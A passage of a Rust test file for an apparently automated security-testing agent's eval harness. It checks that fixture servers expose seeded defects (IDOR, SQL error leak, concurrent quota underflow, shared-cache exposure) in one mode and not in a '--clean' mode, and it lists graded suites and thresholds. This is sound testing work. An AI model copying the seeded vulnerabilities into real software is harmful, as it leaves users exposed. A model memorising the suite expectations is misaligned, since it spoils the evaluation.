                panic!(
                    "line {line}: the `start_fixture(..) else {{ .. }}` arm in `{owner}` neither \
                     ends the test (`return;`, `return ( .. );`, `break;` or `panic!`) nor cites \
                     the allowance that skipping is permitted for lack of python3 (`{}`). An arm \
                     that falls through keeps running the test body with no fixture at all and \
                     still reports ok.",
                    guard_oneline(&body, 160)
                );
            }
        }
        checked_skips += 1;
    }
    assert!(
        checked_skips >= 10,
        "this guard found {checked_skips} `let Some(fx) = start_fixture(..) else` skip arms, and \
         the file ships 13. A number this far below means the idiom was renamed or bypassed: \
         retarget the guard deliberately, in the same commit, instead of letting it idle."
    );

    //---- (2) every defect/clean zip has its length pin before it in the same fn ---------------
    let mut checked_zips = 0usize;
    for z in guard_indices(&code, ".zip(") {
        let ls = guard_line_start(&code, z);
        let recv = code[ls..z].trim_start().to_owned();
        let open = z + ".zip".len();
        let Some(close) = guard_pair(&code, open) else {
            continue;
        };
        let arg = code[open + 1..close].trim().to_owned();
        let names_defect = |s: &str| s.contains("defect") && s.contains(".iter()");
        let names_clean = |s: &str| s.contains("clean") && s.contains(".iter()");
        let is_drift_pair = (names_defect(&recv) && names_clean(&arg))
            || (names_clean(&recv) && names_defect(&arg));
        if !is_drift_pair {
            continue;
        }
        let (fs, _) = guard_region(&starts, z, len);
        let owner = guard_fn_name(&code, fs);
        let line = guard_line(SELF, z);
        let win = &code[fs..z];
        let mut pinned = false;
        let mut p = 0usize;
        while let Some(k) = win[p..].find("assert_eq!") {
            let at = p + k;
            p = at + 1;
            let open2 = at + "assert_eq!".len();
            let Some(c2) = guard_pair(win, open2) else {
                continue;
            };
            let args = guard_split_args(&win[open2 + 1..c2]);
            let a0 = args.first().copied().unwrap_or("");
            let a1 = args.get(1).copied().unwrap_or("");
            if matches!(
                (a0, a1),
                ("defect.len()", "clean.len()") | ("clean.len()", "defect.len()")
            ) {
                pinned = true;
                break;
            }
        }
        if !pinned {
            panic!(
                "line {line}: the defect/clean `zip` in `{owner}` (receiver `{recv}`, argument \
                 `{arg}`) has no `assert_eq!(defect.len(), clean.len(), ..)` BEFORE it in the \
                 same fn. `zip` truncates to the shorter side, so a fixture that grew a row in \
                 one mode only silently shifts every later row against the wrong partner. Pin \
                 the two lengths above the zip -- and if you are reordering this fn, the pin \
                 must stay before the zip, not after it.",
            );
        }
        checked_zips += 1;
    }
    assert!(
        checked_zips >= 3,
        "this guard checked {checked_zips} defect/clean `zip`(s), and the file ships 3 \
         (cve-2021-43798, default-secret, graphql-authority). Fewer means the operands were \
         renamed or the idiom changed: retarget the guard rather than let it pass by checking \
         nothing."
    );
}

#[test]
fn shipped_suites_parse_and_point_at_real_files() {
    let opts = EvalOpts::default();
    let suites = load_suites(&crate_root(), &opts).unwrap();
    let names: Vec<&str> = suites.iter().map(|s| s.name.as_str()).collect();
    assert_eq!(
        names,
        [
            "agent-api",
            "agent-diff",
            "agent-memory",
            "agent-spa-clean",
            "agent-spa-noauth",
            "agent-spa",
            // The verb-differential BFLA pair: `bfla-verb` proves a different-verb probe finds
            // the filter keyed on the literal method; `bfla-verb-clean` proves the same agent
            // stays quiet once the guard reads the effective method. `xxe`/`xxe-clean` and
            // `race`/`race-clean` ship for the same reason; this pair is what G17 needed.
            "bfla-verb-clean",
            "bfla-verb",
            // The read-cap pair. `big-body` hides its ONLY defect at byte 66,001 of 70,800-byte
            // answers — past the executor's 65,536 B read cap — so the agent can neither see the
            // defect nor honestly claim it is absent; `big-body-clean` serves the same shapes with
            // the marker removed. What the pair gates is not recall (both suites expect no finding)
            // but `min_inconclusive_cases = 11`: the measured count of cases the four truncation
            // arms of `judge.rs` hold Inconclusive per run. Delete any one arm and the floor goes
            // red, which is the only end-to-end proof those arms do anything — the pre-pair survey
            // counted 160 captures / 474 requests with zero over-cap responses on the suites these
            // gates could reach, so without this fixture all four arms could be removed with every
            // other suite still green at threshold level (unit tests would red).
            "big-body-clean",
            "big-body",
            // The browser storage pair: `browser-storage` replays a recorded crawl report through
            // `web::parse_playwright` and requires the two JWTs + Slack-format token to be High
            // `web.storage_secret`, the credential-NAMED non-secrets to be Low review rows, and the
            // dead URL to be `web.unreachable` and not a JS exception; `browser-storage-clean`
            // replays the same routes with the real credentials moved to an HttpOnly cookie and
            // requires the residue to stay Low, with ZERO credential bookings. The pair replaces
            // "not graded, needs Docker": the parser is pure, so its wire contract with the Node
            // classifier is now offline-gradeable (see tests/fixtures/browser-storage/record.mjs).
            "browser-storage-clean",
            "browser-storage",
            // The cache-key attack-surface pair: `cache-key` proves the agent FINDS unkeyed
            // cache fragments (a query-omitting varnish key served through `/` and
            // `/docs/1/page`, verified `x-cache: HIT` + byte-identical repeats), and
            // `cache-key-clean` proves the same agent on the key-the-full-target deployment
            // reports nothing. Same fixture, one line of key logic apart.
            "cache-key-clean",
            "cache-key",
            "cache",
            "cve-2021-43798-clean",
            "cve-2021-43798",
            // The vendor-default shared-secret pair. `default-secret` proves the differential is
            // *found* (refused anonymously / opened by the published default / refused for a
            // wrong value); `default-secret-clean` proves the same agent stays quiet when the
            // deployment rotated the shipped values. Both are required: the class's whole claim
            // is a comparison, and a suite on the vuln side alone is satisfied by a detector
            // that fires on any 401.
            "default-secret-clean",
            "default-secret",
            // The Ghostcat (CVE-2020-1938) pair. `ghostcat` proves the three-leg AJP include
            // differential is *found* on a connector whose attribute policy honours
            // `javax.servlet.include.*`; `ghostcat-clean` proves the same agent claims nothing
            // from the same open connector once the shipped policy refuses the attribute
            // (measured 9.0.31 default, `unknownAttribute`). The pair is not optional for this
            // class: the vulnerable shape and the patched shape differ in exactly one answer
            // (200+descriptor vs 403), so a goal-side suite alone is satisfied by a detector
            // that fires on any status difference — and the fixture carries no version token or
            // `Server:` header, so nothing else can tell them apart either.
            "ghostcat-clean",
            "ghostcat",
            // The operation-authority pair: `graphql-authority` proves the batched-document escape
            // is *found* (solo refusal + batch element 2 served), `graphql-authority-clean` proves
            // the same agent stays quiet when the handler decides per field. Same fixture, one flag.
            "graphql-authority-clean",
            "graphql-authority",
            "graphql",
            "qa-api",
            "qa-repo",
            "race-clean",
            "race",
            "security-deep",
            // The well-known-path pair. `well-known` requires the two root dotfile leaks to be
            // reported as `sensitive_exposure` and the verdict to be NO_GO; `well-known-clean`
            // starts the same fixture with the dotfiles removed and requires ZERO findings, which
            // is the only graded guard against `is_sensitive_path` re-treating a published
            // RFC 8615 discovery document behind a context path (`/tenant/v1/.well-known/...`)
            // as a hidden dotfile. The mounted OIDC doc is an unsecured spec op, so the contract
            // read fetches it on every run -- the FP cannot hide behind "the agent never looked".
            "well-known-clean",
            "well-known",
            "whitebox-exploit",
            // The XML-intake pair. `xxe` proves the class is *found* on a target whose parser
            // resolves external entities; `xxe-clean` proves the same agent stays quiet on the
            // hardened one. Both are needed: a suite on its own is satisfied by an agent that
            // fires on anything, and `race`/`race-clean` ship for exactly the same reason.
            "xxe-clean",
            "xxe"
        ]
    );
    for s in &suites {
        for p in [
            &s.target.server,
            &s.target.spec,
            &s.target.roles,
            &s.target.path,
            &s.target.browser_report,
        ]
        .into_iter()
        .flatten()
        .chain(s.target.repo.iter().flat_map(|r| &r.commits))
        {
            assert!(rel(&crate_root(), p).exists(), "{}: {p} is missing", s.name);
        }
        assert!(
            s.thresholds.min_recall >= 0.85,
            "{}: threshold must not be loosened silently",
            s.name
        );
    }
    let qa = suites.iter().find(|s| s.name == "qa-api").unwrap();
    assert_eq!(
        qa.expect
            .iter()
            .filter(|e| !e.optional && !e.known_gap)
            .count(),
        7,
        "one required expectation per seeded bug"
    );
    let agent = suites.iter().find(|s| s.name == "agent-api").unwrap();
    assert_eq!(
        agent.expect.len(),
        7,
        "the agent suite lists every seeded bug (known gaps flagged)"
    );
}

#[test]
fn suite_selection_by_name() {
    let root = crate_root();
    let one = load_suites(
        &root,
        &EvalOpts {
            suites: vec!["qa-repo".into()],
            ..Default::default()
        },
    )
    .unwrap();
    assert_eq!(one.len(), 1);
    let two = load_suites(
        &root,
        &EvalOpts {
            suites: vec!["qa-repo,qa-api".into()],
            ..Default::default()
        },
    )
    .unwrap();
    assert_eq!(two.len(), 2);
    let err = load_suites(
        &root,
        &EvalOpts {
            suites: vec!["nope".into()],
            ..Default::default()
        },
    )
    .unwrap_err();
    assert!(err.to_string().contains("unknown suite 'nope'"));
}

#[test]
fn env_guard_restores_previous_values() {
    let _l = ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let k = "READYHAI_EVAL_TEST_ONLY_VAR";
    let n = "READYHAI_EVAL_TEST_ONLY_UNSET";
    // SAFETY: names are private to this test and ENV_LOCK is held.
    unsafe { std::env::set_var(k, "before") };
    {
        let mut g = EnvGuard::new();
        g.set(k, "during");
        g.set(n, "during");
        assert_eq!(std::env::var(k).unwrap(), "during");
        g.unset(k);
        assert!(std::env::var(k).is_err());
    }
    assert_eq!(std::env::var(k).unwrap(), "before");
    assert!(std::env::var(n).is_err());
    unsafe { std::env::remove_var(k) };
    assert_eq!(role_env("ali ce"), "RH_ALI_CE_TOKEN");
}

#[test]
fn fixture_starts_serves_and_counts_requests() {
    let script = crate_root().join("tests/fixtures/qa-api/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-fixture-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let Some(fx) = start_fixture(&script, &dir.join("req.log"), &[]) else {
        let _ = std::fs::remove_dir_all(&dir);
        return;
    };
    assert_eq!(fx.requests(), 0, "the readiness probe is not counted");
    let c = reqwest::blocking::Client::new();
    for _ in 0..3 {
        let r = c.get(format!("{}/health", fx.url())).send().unwrap();
        assert!(r.status().is_success());
    }
    assert_eq!(fx.requests(), 3);
    let port = fx.port;
    drop(fx);
    assert!(
        TcpStream::connect_timeout(
            &SocketAddr::from((Ipv4Addr::LOCALHOST, port)),
            Duration::from_millis(300)
        )
        .is_err(),
        "the server is killed on drop"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn the_spa_fixture_has_a_login_wall_a_catch_all_and_three_switchable_bugs() {
    use reqwest::blocking::Client;
    let script = crate_root().join("tests/fixtures/spa-next/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-spa-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();
    for clean in [false, true] {
        let args: Vec<String> = clean.then(|| "--clean".to_string()).into_iter().collect();
        let Some(fx) = start_fixture(&script, &dir.join(format!("req-{clean}.log")), &args) else {
            break;
        };
        let u = |p: &str| format!("{}{p}", fx.url());
        let alice = |p: &str| c.get(u(p)).bearer_auth("alice-token");
        // the login wall: 307 to /login, a password field there, and a session gets through
        let r = c.get(u("/")).send().unwrap();
        assert_eq!(r.status().as_u16(), 307);
        assert!(
            r.headers()["location"]
                .to_str()
                .unwrap()
                .starts_with("/login")
        );
        let login = c.get(u("/login")).send().unwrap().text().unwrap();
        assert!(login.contains("type=\"password\"") && login.contains("/_next/static/"));
        assert_eq!(alice("/").send().unwrap().status().as_u16(), 200);
        // the catch-all: unknown paths are one and the same 200 shell
        let a = c.get(u("/rh0123456789ab")).send().unwrap();
        assert_eq!(a.status().as_u16(), 200);
        let (a, b) = (
            a.text().unwrap(),
            c.get(u("/pricing")).send().unwrap().text().unwrap(),
        );
        assert_eq!(a, b);
        assert!(a.contains("_buildManifest.js") && a.contains("page-abc123.js"));
        // what a spec-less agent can learn from
        let manifest = c
            .get(u("/_next/static/rhBuild01/_buildManifest.js"))
            .send()
            .unwrap()
            .text()
            .unwrap();
        assert!(manifest.contains("\"/orders/[id]\"") && manifest.contains("__rewrites"));
        let chunk = c
            .get(u("/_next/static/chunks/app/(main)/settings/page-abc123.js"))
            .send()
            .unwrap()
            .text()
            .unwrap();
        assert!(chunk.contains("\"/api/profile\"") && chunk.contains("api.example.invalid"));
        assert!(
            c.get(u("/sitemap.xml"))
                .send()
                .unwrap()
                .text()
                .unwrap()
                .contains("/pricing")
        );
        assert_eq!(
            c.get(u("/_next/static/nope.js"))
                .send()
                .unwrap()
                .status()
                .as_u16(),
            404
        );
        // the API needs a Bearer token
        assert_eq!(
            c.get(u("/api/orders")).send().unwrap().status().as_u16(),
            401
        );
        assert_eq!(alice("/api/orders").send().unwrap().status().as_u16(), 200);
        // bug 1: bob's order 3 for alice
        let idor = alice("/api/orders/3").send().unwrap().status().as_u16();
        // bug 2: a quote in q leaks a SQL error and a stack trace
        let leak = alice("/api/orders?q=%27").send().unwrap();
        let (leak_status, leak_body) = (leak.status().as_u16(), leak.text().unwrap());
        // bug 3: bad paging
        let paging = alice("/api/orders?limit=-1")
            .send()
            .unwrap()
            .status()
            .as_u16();
        if clean {
            assert_eq!((idor, leak_status, paging), (404, 200, 400));
        } else {
            assert_eq!((idor, leak_status, paging), (200, 500, 500));
            assert!(leak_body.contains("SQLITE_ERROR") && leak_body.contains(".js:"));
        }
        // an order of your own is readable in both
        assert_eq!(
            alice("/api/orders/1").send().unwrap().status().as_u16(),
            200
        );
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// The `cache` suite's value lives entirely in its negative controls, and a
/// control nobody checks has a way of quietly becoming a positive. This pins the
/// fixture's exact wire shape in both modes: the one seeded defect, each shape
/// that must stay unreported, and the fact that `--clean` really does switch the
/// defect off. That last assertion is the suite's non-vacuity guarantee in code:
/// without it, the `expect` row could be earned by something other than the
/// defect. What these header values *mean* is judged (and tested) separately in
/// `agent::oracle::cache` / `agent::oracle::tests`, which assert the same
/// literal strings, so the two halves meet here rather than this test
/// reimplementing a classifier. Proven by hand too: `RH_FIXTURE_CLEAN=1 cargo run
/// -- eval --suite cache --k 1` fails recall, `cargo run -- eval --suite cache
/// --k 2` passes.
#[test]
fn the_cache_fixture_seeds_one_shared_cache_exposure_and_four_controls() {
    use reqwest::blocking::Client;
    let script = crate_root().join("tests/fixtures/cache/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-cache-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = Client::new();
    for clean in [false, true] {
        let args: Vec<String> = clean.then(|| "--clean".to_string()).into_iter().collect();
        let Some(fx) = start_fixture(&script, &dir.join(format!("req-{clean}.log")), &args) else {
            break;
        };
        let cc = |p: &str| -> String {
            c.get(format!("{}{p}", fx.url()))
                .send()
                .unwrap()
                .headers()
                .get("cache-control")
                .and_then(|v| v.to_str().ok())
                .unwrap_or("<none>")
                .to_string()
        };
        let cookie = |p: &str| -> bool {
            c.get(format!("{}{p}", fx.url()))
                .send()
                .unwrap()
                .headers()
                .contains_key("set-cookie")
        };
        let safe = "private, no-store";
        // the seeded defect: a personalised response (it sets a cookie) that a
        // shared cache is invited to store and reuse. Clean mode must turn it
        // off, and it is the only route whose directive changes to `no-store`
        // while still carrying identity.
        assert_eq!(
            cc("/account/summary"),
            if clean {
                safe
            } else {
                "public, max-age=604800"
            }
        );
        assert!(
            cookie("/account/summary"),
            "the defect needs the identity marker in the same response"
        );
        // control 1: cacheable for a whole day, but `private` + `Vary: Cookie`
        // make it per-user by construction, so there is nothing shared to leak.
        assert_eq!(
            cc("/account/private"),
            if clean {
                safe
            } else {
                "private, max-age=86400"
            }
        );
        assert!(
            c.get(format!("{}/account/private", fx.url()))
                .send()
                .unwrap()
                .headers()
                .contains_key("vary"),
            "`Vary: Cookie` is half of why this one is not a finding"
        );
        assert!(cookie("/account/private"));
        // control 2: a cacheable directive next to a counter that counts MISSES
        // (`x-cache-hits` is 0 on every response). Reading the header name as
        // "this came from the cache" is the classic error, and there is no
        // identity marker here for a finding to attach to either.
        // Not switched off by clean mode either: with no identity marker there
        // is nothing to leak, so this shape is not a defect and must stay
        // public in the clean run too.
        assert_eq!(cc("/api/counter"), "public, max-age=3600");
        let counter = c.get(format!("{}/api/counter", fx.url())).send().unwrap();
        assert_eq!(counter.headers()["x-cache"], "MISS");
        assert_eq!(counter.headers()["x-cache-hits"], "0");
        assert!(!cookie("/api/counter"));
        // control 3: presence-only CDN furniture on a `no-store` response. These
        // headers prove a cache is in front of the origin and nothing else.
        let furniture = c.get(format!("{}/health", fx.url())).send().unwrap();
        assert_eq!(furniture.headers()["cache-control"], "no-store");
        for name in [
            "via",
            "x-served-by",
            "x-amz-cf-pop",
            "cf-ray",
            "server-timing",
        ] {
            assert!(
                furniture.headers().contains_key(name),
                "{name} should be present to test that presence alone is ignored"
            );
        }
        assert_eq!(furniture.headers()["age"], "10800");
        // control 4: an origin-side expiry hint that is also `private`, with a
        // six-hour `Age` (normal for stale-while-revalidate, so useless as a
        // signal in either direction)
        assert_eq!(
            cc("/api/stale"),
            if clean {
                safe
            } else {
                "max-age=60, stale-while-revalidate=86400, private"
            }
        );
        // control 5: a refusal that still sets a cookie. Only 2xx is judged, so
        // the status matters as much as the headers here.
        let forbidden = c
            .get(format!("{}/account/forbidden", fx.url()))
            .send()
            .unwrap();
        assert_eq!(forbidden.status().as_u16(), 403);
        assert!(forbidden.headers().contains_key("set-cookie"));
        // control 6: an immutable public static asset with no identity on it at
        // all, identical in clean mode: a shared entry for it is correct
        // behaviour, so the clean run still has a public response on it and still
        // has to stay silent about it.
        let asset = c.get(format!("{}/assets/app.js", fx.url())).send().unwrap();
        assert!(
            asset.headers()["cache-control"]
                .to_str()
                .unwrap()
                .contains("immutable")
        );
        assert!(!asset.headers().contains_key("set-cookie"));
        // The fixture must also stay quiet about everything else. A 501 on an
        // unhandled method, or a write whose status contradicts its own schema,
        // is a real defect the run would report - and it would then compete with
        // the one class this suite is meant to measure.
        for m in [
            reqwest::Method::PUT,
            reqwest::Method::PATCH,
            reqwest::Method::OPTIONS,
        ] {
            let r = c
                .request(m.clone(), format!("{}/account/summary", fx.url()))
                .send()
                .unwrap();
            assert_eq!(r.status().as_u16(), 405, "{m} must not answer 5xx");
        }
        assert!(
            c.head(fx.url()).send().unwrap().status().is_success(),
            "HEAD must not answer 5xx"
        );
        let post = |body: &str| {
            c.post(format!("{}/api/quote", fx.url()))
                .header("Content-Type", "application/json")
                .body(body.to_string())
                .send()
                .unwrap()
                .status()
                .as_u16()
        };
        assert_eq!(post("{}"), 201, "the spec declares no required field");
        assert_eq!(post("{not json"), 400);
        assert_eq!(post(r#"{"id":1}"#), 400, "an undeclared field is refused");
        assert_eq!(post(r#"{"qty":"x"}"#), 422);
        assert_eq!(post(r#"{"qty":null}"#), 422);
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// The `race` suites rest on two facts, and both are pinned here instead of being
/// argued in a comment.
///
/// 1. **The burst target is determined by the spec, not by luck.** A plan without a
///    diff contributes exactly one concurrency burst, taken from the POST-with-body
///    operations, so the spec declares exactly one `post` - on the route whose GET is
///    the read-back. If a second POST were ever added, `race` would silently start
///    measuring a different endpoint while still asserting the same finding.
///
/// 2. **The underflow is an artifact of overlap, not of the handler.** Five *sequential*
///    spends stop the racy counter at exactly zero with two refusals (each caller reads
///    what the last one left), while five barrier-released ones drive it to -2 because
///    every handler decided from a pre-critical-section read. So the finding cannot be
///    earned by a run that never overlapped its requests. `--clean` decides *and* writes
///    under one lock: it grants exactly three and refuses two in both orders, so the
///    same driver reports nothing there. That asymmetry is the non-vacuity guarantee in
///    code; `race` and `race-clean` are the same driver as an eval gate.
///
/// The remaining assertions keep the fixture's own hygiene from competing with the
/// class under test: everything is uncacheable, unhandled methods answer 405 rather
/// than 5xx, HEAD is answered, and undeclared fields are refused - the harness probes
/// all of those, and a defect on any of them would be reported alongside (and would
/// dilute) the one finding these suites grade.
#[test]
fn the_race_fixture_underflows_only_under_concurrency() {
    use reqwest::blocking::Client;
    use std::sync::Barrier;
    let script = crate_root().join("tests/fixtures/race/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-race-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let route = "/api/a-quota/consume";

    // The spec shape that makes the burst target deterministic.
    let spec: serde_json::Value = serde_json::from_str(
        &std::fs::read_to_string(crate_root().join("tests/fixtures/race/openapi.json")).unwrap(),
    )
    .unwrap();
    let paths = spec["paths"].as_object().unwrap();
    let posts: Vec<&str> = paths
        .iter()
        .filter(|(_, ops)| ops.get("post").is_some())
        .map(|(p, _)| p.as_str())
        .collect();
    assert_eq!(posts, [route], "exactly one burstable POST");
    assert!(
        paths[route].get("get").is_some(),
        "the burst reads back the same path it writes"
    );
    assert_eq!(
        paths.values().filter(|o| o.get("get").is_some()).count(),
        3,
        "banner, liveness and the read-back"
    );
    assert!(
        serde_json::to_string(&paths[route]["post"])
            .unwrap()
            .contains("409"),
        "a refusal must be a documented response, not the undefined half of a judgement"
    );

    let c = Client::new();
    let observed: Vec<(bool, &str, Vec<u16>, i64)> = {
        let mut out = vec![];
        for clean in [false, true] {
            for order in ["sequential", "concurrent"] {
                let args: Vec<String> = clean.then(|| "--clean".to_string()).into_iter().collect();
                let Some(fx) = start_fixture(
                    &script,
                    &dir.join(format!("req-{clean}-{order}.log")),
                    &args,
                ) else {
                    break;
                };
                let url = format!("{}{route}", fx.url());
                let spend = || -> u16 {
                    // `remaining` is returned on the refusal too, so the counter is only
                    // ever read from the dedicated GET; that is the read the judge makes.
                    let r = c
                        .post(&url)
                        .header("Content-Type", "application/json")
                        .body("{}")
                        .send()
                        .unwrap();
                    r.status().as_u16()
                };
                let statuses: Vec<u16> = if order == "sequential" {
                    (0..5).map(|_| spend()).collect()
                } else {
                    let gate = Barrier::new(5);
                    std::thread::scope(|s| {
                        (0..5)
                            .map(|_| {
                                s.spawn(|| {
                                    gate.wait();
                                    spend()
                                })
                            })
                            .collect::<Vec<_>>()
                            .into_iter()
                            .map(|h| h.join().unwrap())
                            .collect()
                    })
                };
                let body: serde_json::Value = c.get(&url).send().unwrap().json().unwrap();
                let remaining = body["remaining"].as_i64().unwrap();
                assert_eq!(
                    fx.requests(),
                    6,
                    "five spends and one read-back, nothing incidental (the readiness probe is not logged)"
                );
                out.push((clean, order, statuses, remaining));
                drop(fx);
            }
        }
        out
    };

    let find = |clean: bool, order: &str| -> (Vec<u16>, i64) {
        let (_, _, statuses, remaining) = observed
            .iter()
            .find(|(c, o, _, _)| *c == clean && *o == order)
            .expect("four cases");
        (statuses.clone(), *remaining)
    };
    let granted = |s: &[u16]| s.iter().filter(|&&code| code == 200).count();

    // THE FINDING, and only here.
    let (racy_par, neg) = find(false, "concurrent");
    assert!(
        neg < 0,
        "five overlapping spends of a three-unit quota must overshoot, got {neg}"
    );
    assert_eq!(
        granted(&racy_par),
        5,
        "every handler believed there was quota"
    );
    // THE CONTROL on the same handler: identical requests, one at a time, cannot
    // produce a negative counter.
    let (racy_seq, zero) = find(false, "sequential");
    assert_eq!(
        (granted(&racy_seq), zero),
        (3, 0),
        "sequential spends must stop at exactly zero"
    );
    // THE FIX: atomic in both orders, so the burst has nothing to report either way.
    for order in ["sequential", "concurrent"] {
        let (statuses, remaining) = find(true, order);
        assert_eq!(
            (granted(&statuses), remaining),
            (3, 0),
            "--clean must be atomic in {order}"
        );
        assert!(
            statuses.contains(&409),
            "--clean keeps refusals visible, so silence cannot come from hiding them"
        );
    }

    // Hygiene, on a fresh instance: nothing here may look like a defect.
    let fx = Fixture::start(&script, &dir.join("req-hygiene.log"), &[]).unwrap();
    let base = fx.url().to_string();
    assert_eq!(
        c.get(&base).send().unwrap().headers()["cache-control"],
        "private, no-store"
    );
    assert_eq!(
        c.get(format!("{base}{route}")).send().unwrap().headers()["cache-control"],
        "private, no-store",
        "a cached read-back would be a different class of evidence"
    );
    for m in [
        reqwest::Method::PUT,
        reqwest::Method::PATCH,
        reqwest::Method::DELETE,
        reqwest::Method::OPTIONS,
    ] {
        let r = c
            .request(m.clone(), format!("{base}{route}"))
            .send()
            .unwrap();
        assert_eq!(r.status().as_u16(), 405, "{m} must not answer 5xx");
    }
    assert!(
        c.head(format!("{base}{route}"))
            .send()
            .unwrap()
            .status()
            .is_success(),
        "HEAD must not answer 5xx"
    );
    let post = |body: &str| {
        c.post(format!("{base}{route}"))
            .header("Content-Type", "application/json")
            .body(body.to_string())
            .send()
            .unwrap()
            .status()
            .as_u16()
    };
    assert_eq!(post("{not json"), 400);
    assert_eq!(post(r#"{"qty":1}"#), 400, "an undeclared field is refused");
    assert_eq!(post("{}"), 200, "the operation declares no fields");
    assert_eq!(
        c.get(format!("{}/nope", base))
            .send()
            .unwrap()
            .status()
            .as_u16(),
        404
    );
    let _ = std::fs::remove_dir_all(&dir);
}

fn change_spec(extra: &str) -> SuiteSpec {
    parse_suite(
        &format!(
            r#"
name = "d"
kind = "agent"
[target]
server = "s.py"
spec = "o.json"
[target.repo]
commits = ["a", "b"]
[change]
operations = ["GET /search"]
{extra}
[[expect]]
id = "a"
rule = "server_error"
"#
        ),
        "t",
    )
    .unwrap()
}

#[test]
fn the_agent_diff_suite_file_is_a_valid_change_suite_over_real_fixture_directories() {
    let root = crate_root();
    let text = std::fs::read_to_string(root.join("tests/eval/agent-diff.toml")).unwrap();
    let s = parse_suite(&text, "agent-diff").unwrap();
    let c = s.change.as_ref().expect("a [change] table");
    assert_eq!(c.operations, ["GET /search"]);
    assert!(c.planned_first && (c.min_sent - 1.0).abs() < 1e-9);
    let commits = &s.target.repo.as_ref().unwrap().commits;
    assert_eq!(commits.len(), 2);
    assert!(commits.iter().all(|d| root.join(d).is_dir()), "{commits:?}");
}

#[test]
fn memory_blocks_are_validated_and_the_shipped_suite_has_one() {
    let suite = |kind: &str, extra: &str, memory: &str| {
        let t = format!(
            "name = \"m\"\nkind = \"{kind}\"\n[target]\nserver = \"s.py\"\nroles = \"r\"\n{extra}\n{memory}\n[[expect]]\nid = \"a\"\nrule = \"x\"\n"
        );
        parse_suite(&t, "t")
            .map(|s| s.memory.map(|m| m.runs))
            .map_err(|e| format!("{e:#}"))
    };
    assert_eq!(
        suite("agent", "", "[memory]"),
        Ok(Some(2)),
        "two runs by default"
    );
    assert_eq!(suite("agent", "", "[memory]\nruns = 3"), Ok(Some(3)));
    assert_eq!(suite("agent", "", ""), Ok(None));
    assert!(
        suite("qa", "", "[memory]")
            .unwrap_err()
            .contains("kind agent")
    );
    for runs in ["runs = 1", "runs = 6"] {
        assert!(
            suite("agent", "", &format!("[memory]\n{runs}"))
                .unwrap_err()
                .contains("2..=5"),
            "{runs}"
        );
    }
    assert!(
        suite(
            "agent",
            "[target.repo]\ncommits = [\"a\", \"b\"]",
            "[memory]"
        )
        .unwrap_err()
        .contains("cannot be combined")
    );
    assert!(suite("agent", "", "[memory]\nbogus = 1").is_err());
    let text = std::fs::read_to_string(crate_root().join("tests/eval/agent-memory.toml")).unwrap();
    let s = parse_suite(&text, "agent-memory").unwrap();
    assert_eq!(s.memory.as_ref().map(|m| m.runs), Some(2));
    assert_eq!(s.expect.len(), 7, "the same seven seeded bugs as agent-api");
}

/// A two-run series: run 1 found one authz defect, run 2 found it again.
fn memory_series(
    still_open: bool,
    probe_first: bool,
    drop_case: bool,
) -> (SuiteSpec, Vec<crate::agent::AgentRunReport>) {
    use crate::agent::fixtures::{planned, report, result};
    use crate::agent::memory::{DefectLine, SinceLastRun};
    use crate::agent::{OracleCheck, OracleOutcome, Severity, TriagedDefect, Verdict};
    let fp = crate::agent::memory::fingerprint("authz", "/admin");
    let defect = || TriagedDefect {
        id: "DEF-001".into(),
        severity: "critical".into(),
        component: "/admin".into(),
        rule: "authz".into(),
        fingerprint: fp.clone(),
        case_ids: vec!["TC-001".into()],
        ..Default::default()
    };
    let line = DefectLine {
        fingerprint: fp.clone(),
        rule: "authz".into(),
        endpoint: "/admin".into(),
        ..Default::default()
    };
    let mk = |id: &str, since: SinceLastRun, order: &[(&str, bool)]| {
        let mut r = report(id);
        r.triaged_defects = vec![defect()];
        let mut res = result("TC-001", "authz", "FAIL");
        res.oracle = Some(OracleOutcome {
            verdict: Verdict::Fail,
            checks: vec![OracleCheck {
                code: "authz".into(),
                verdict: Verdict::Fail,
                severity: Some(Severity::Critical),
                detail: "d".into(),
            }],
            warnings: vec![],
            exploratory: false,
        });
        r.executed_results = vec![res];
        r.planned_cases = order
            .iter()
            .map(|(comp, probe)| {
                let mut c = planned(&format!("TC-{:03}", comp.len()), "authz", "GET", comp);
                if *probe {
                    c.regression_of = vec![fp.clone()];
                }
                c
            })
            .collect();
        r.since_last_run = Some(since);
        r
    };
    let first = mk(
        "run-1",
        SinceLastRun {
            first_run: true,
            committed: true,
            new: vec![line.clone()],
            ..Default::default()
        },
        &[("/", false), ("/admin", false), ("/about", false)],
    );
    let mut order = if probe_first {
        vec![("/admin", true), ("/", false), ("/about", false)]
    } else {
        vec![("/", false), ("/admin", true), ("/about", false)]
    };
    if drop_case {
        order.pop();
    }
    let last = mk(
        "run-2",
        SinceLastRun {
            committed: true,
            still_open: if still_open {
                vec![line.clone()]
            } else {
                vec![]
            },
            new: if still_open { vec![] } else { vec![line] },
            ..Default::default()
        },
        &order,
    );
    let spec = parse_suite(
            "name = \"m\"\nkind = \"agent\"\n[target]\nserver = \"s.py\"\n[memory]\n[[expect]]\nid = \"a\"\nrule = \"authz\"\ncomponent = \"/admin\"\n",
            "t",
        )
        .unwrap();
    (spec, vec![first, last])
}

#[test]
fn memory_checks_name_what_a_series_got_wrong() {
    let names = |cs: &[Check]| {
        cs.iter()
            .filter(|c| !c.ok)
            .map(|c| c.name.clone())
            .collect::<Vec<_>>()
    };
    let (spec, reps) = memory_series(true, true, false);
    let cs = memory_checks(&spec, &reps);
    assert_eq!(cs.len(), 4);
    assert!(names(&cs).is_empty(), "{cs:?}");
    // the defect is reported new again instead of still open
    let (spec, reps) = memory_series(false, true, false);
    assert_eq!(
        names(&memory_checks(&spec, &reps)),
        ["memory: seeded defects still open"]
    );
    // the probe is not first
    let (spec, reps) = memory_series(true, false, false);
    assert_eq!(
